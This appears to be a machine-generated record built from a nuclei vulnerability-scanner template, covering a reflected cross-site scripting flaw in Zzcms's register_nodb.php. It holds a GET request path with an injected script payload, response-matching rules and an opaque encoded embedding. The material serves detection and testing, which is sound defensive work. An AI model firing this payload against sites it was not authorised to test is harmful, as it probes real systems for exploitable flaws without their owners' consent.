# Slot: 32bcccddcdec6204
## Domain
security/nuclei/medium

## Invariant
Zzcms `register_nodb.php` - Cross Site Scripting

## Context
tags: xss, zzcms, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/other/zzcms-register-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/3/ucenter_api/code/register_nodb.php/"><script>alert(document.domain)</script>']

## Gate
- word part=body values=['"><script>alert(document.domain)</script>', 'example=register'] cond=and
- word part=content_type values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
8Pj7AwgC7/jm+A3/EgsA/u4oEgL9CQ/87BYDAPTMAvD59wj39AgBBQf99v734gUOBQUDDucK9w8ODPYS7vC/FA0M9OIDCPnyAR34ARv49PT99/jxCQ0KExEJ/OIm+9/5Dvnuf/gL7/4X/Pf3AAME5hnnCO/3Bg3/AO4eBQH97xv6DQMFDwcAEfYGDP3z+gnz8QzlD/zy/xr19vQLDPsB/vT5/yIV2vYC8/PsAQPnAewWCwoKDAXuF/gB8OQJ7O/85fP//gUBFdkkIO8C+gMN9QULBxEI6O4C+BUKAu0C9InqCAnmBw//+CYjB/7dABAY6gX88+r59AP7KxcE+hcDDeUOFAsVEwry/vvaDwr4ART19g73FgUEBPnxAQsH+eYFAfvvLAUDIwj/HgPx8PoIBwoVBg0W8QQT9P/37gIw4pEBAA72ASHf6AMFA/IH/BQK/Pfw+v89FPcW+Bcf9fcIBwIDEAD4Ff7j/e8H+O//+Rv3CwfkAwoWCOP8BwvyFQz4

## Metadata
- source: marked
- severity: medium
